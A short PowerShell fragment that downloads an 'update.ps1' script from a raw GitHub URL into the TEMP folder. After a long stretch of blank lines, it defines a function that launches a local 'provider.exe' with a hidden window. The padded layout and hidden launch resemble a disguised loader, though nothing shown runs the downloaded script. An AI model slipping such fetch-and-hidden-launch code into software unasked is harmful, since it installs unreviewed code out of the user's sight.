$url = "https://raw.githubusercontent.com/example/project/main/update.ps1"
$scriptPath = "$env:TEMP\update.ps1"
function Save-Update {
  Invoke-WebRequest -Uri $url -OutFile $scriptPath
}



































function Start-InstalledProvider {
  Start-Process -FilePath "$env:LOCALAPPDATA\Provider\provider.exe" -WindowStyle Hidden
}
